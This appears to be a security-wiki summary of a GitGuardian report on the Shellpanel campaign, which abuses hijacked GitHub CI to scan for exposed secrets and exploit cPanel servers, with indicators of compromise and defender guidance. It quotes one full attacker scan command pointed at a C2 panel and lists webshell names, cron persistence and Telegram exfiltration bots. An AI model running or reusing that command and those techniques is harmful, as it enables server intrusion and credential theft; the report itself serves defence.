# Shellpanel Dec 2026 wave: hijacked GitHub CI scans the internet for secrets

**Category:** ops
**First seen:** 2026-12-08 to 2026-12-14 (December wave); GitGuardian report 2026-12-16
**Last verified:** 2026-12-16 (this wiki, 534th sweep; GitGuardian report full text re-read)

## What happened

GitGuardian published **"Your CI Is Scanning the Internet: Inside the Shellpanel Campaign"** (December 16, 2026) by Gaetan Ferry, documenting a December 8-14 surge in the Shellpanel campaign. The campaign abuses compromised GitHub accounts to run an internet scanner inside GitHub Actions CI.

JFrog named the campaign Shellpanel and linked it to `testmetest`; Socket first documented it in July 2026. The December wave infected **144 additional repositories**; total added since Socket's first publication reaches about 700 repositories. About 15% of the latest wave's victims overlap with GhostAction victims.

## What the scanner did

GitGuardian sampled 200 victim repositories (116 still live at analysis time), totaling about 1,100 scanner runs and roughly 6,000 hours of scanning; 627 runs had collectable logs.

In those 627 logged runs the scanner:

- Exploited **CVE-2026-41940** (cPanel/WHM CRLF injection authentication bypass, the campaign's primary chain) **1,167 times**.
- Collected **195,501 credentials**, about **167 secrets per compromised server**.
- Found **10,149 `.env` files** and **69,354 `.git` directories** publicly exposed.
- Reported **1,188 AWS**, **515 Google**, and **106 GitHub credentials**; half of all secrets were email or database credentials.
- Achieved only one persistent shell during collected runs.

## Execution vectors

1. **Malicious workflows** on compromised accounts download the second-stage binary and run it.
2. **Infected build files** since August, including `package.json`, `Makefile`, Dockerfiles and shell scripts, adding the scan command to legitimate CI steps without touching workflows.
3. **Dedicated public repositories** named `ghprobe-[a-f0-9]{10}`, `shellpanel-public-smoke-[a-f0-9]{8}-<TIMESTAMP>`, and `shellpanel-public-smoke-<TIMESTAMP>`. GitGuardian observed **937 such repositories across 772 victim accounts**, still being created at publication. Workflows trigger every few hours and run more than five hours, producing near-perpetual scanning.

Typical command: `PANEL_URL=http://93.152.221[.]74:80 /tmp/.svc ipscan --source random --workers 1000 --exploit CVE-2026-41940 --git --ports 443,80,8080,8443,2083,2082,2087,2086,2096,2078 --git-workers 20 --count 9999999999 --no-reverse`.

## TOOLKIT v2

The second-stage Go binary calls itself **TOOLKIT v2**. It embeds exploits for **25 vulnerabilities**, including CVE-2026-41940 (cPanel/WHM), CVE-2026-44825 (Apache Solr auth bypass) and CVE-2026-33725 (Metabase RCE). Post-exploitation includes SSH key injection, four webshell types, cron persistence at `/etc/cron.d/.cpanel-update`, and webshell drop names `wp-feed-<6chars>.php`, `wp-login-<6chars>.php`, `wp-cron-<6chars>.php`, `tk-<6chars>.cgi`, `tk-<6chars>.py`, `x.php`, `QSNB~NQDO`.

The toolkit includes a secret detection engine with **1,000+ regex patterns across 450 secret types and 130 providers**, plus 105 credential checkers, and extra modes (`envdump`, `certstream`, `crtsh`, `github-scan`, `s3scan`, `find-git`, `gitdump`, `cve`, `check-aws`, `check-smtp`, `replay-creds`). Secrets are exfiltrated to the C2 panel and via two hardcoded Telegram bots (`8377665349` `saison2offi_bot`, `8591974855` `checkeraccesmail_bot`) to chat `-1003766116855` (`ss3`). The toolkit contains French strings, suggesting a French-speaking actor.

## Indicators of compromise

- **C2 IPs:** `93.152.221[.]74`, `191.217.233[.]4`, `91.92.42[.]131`
- **Repository name patterns:** `ghprobe-[a-f0-9]{10}`, `shellpanel-public-smoke-[a-f0-9]{8}-<TIMESTAMP>`, `shellpanel-public-smoke-<TIMESTAMP>`
- **Toolkit hashes:** amd64 `sha256:0deb165601a0118255cc7005933afbaae6b3c3696e22b04105bcbc8c3dd9fe9f`, arm64 `sha256:37e8a9ed8b4828be4ccd395e222be21feff7391599462c7d27413e74afe44e76`, i386 `sha256:bb8c1b823adfc4290761409ecd094dcb204143000ab431f5dec82ddd14ee40f6`
- **Persistence:** `/etc/cron.d/.cpanel-update`, webshell names above
- **Telegram:** bots `8377665349`, `8591974855`; chat `-1003766116855`

## Why this matters

1. **Attackers are running their own detection engines.** TOOLKIT v2 is a polished secret-detection pipeline turned outward against compromised hosts and public repositories.
2. **CI is the scanning platform.** Hijacked accounts turn free GitHub Actions runtime into near-perpetual internet scanning, and the attackers also infect ordinary build files to avoid needing `actions: write`.
3. **cPanel exploitation is the primary chain.** CVE-2026-41940 alone yielded 1,167 exploited servers and 195,501 credentials in the sampled runs.
4. **Compromised accounts persist.** New `ghprobe-*` repositories were still being created at publication; the wave is active, not historical.

## Defender guidance

- Search GitHub accounts you own for unexpected workflow files, modified `package.json`/`Makefile`/Dockerfile/shell build steps, and repositories named `ghprobe-*` or `shellpanel-public-smoke-*`.
- Audit GitHub account sessions, deploy keys, OAuth apps and tokens; enable 2FA and review recent repository creation.
- Review CI logs for `PANEL_URL`, `/tmp/.svc`, `ipscan`, `93.152.221[.]74`, `191.217.233[.]4` and `91.92.42[.]131`.
- Patch cPanel/WHM for CVE-2026-41940 and rotate cPanel, email, database and SSH credentials on any exposed server.
- Scan public `.env` and `.git` exposure; rotate AWS, Google, GitHub, SMTP, SendGrid and database credentials found in such files.
- Add CI egress controls and job time limits; alert on long-running `curl`/scan jobs and new workflow files on dormant accounts.
- Hunt persistence: `/etc/cron.d/.cpanel-update`, the listed webshell filename patterns, and unauthorized SSH authorized_keys entries.

## Monitor forward

- Whether the December wave continues to add `ghprobe-*` repositories after December 16.
- Whether CVE-2026-41940 exploitation shifts to new targets or patched hosts are re-compromised.
- Whether the same hijacked accounts overlap with other CI-abuse campaigns such as GhostAction.

Source: GitGuardian, "Your CI Is Scanning the Internet: Inside the Shellpanel Campaign," December 16, 2026, https://blog.gitguardian.com/shellpanel-github-ci-internet-scanner/

## Tags
- ops
- GitHub-Actions
- CI-CD
- Shellpanel
- cPanel
- secrets-exfiltration
- supply-chain
- GitGuardian
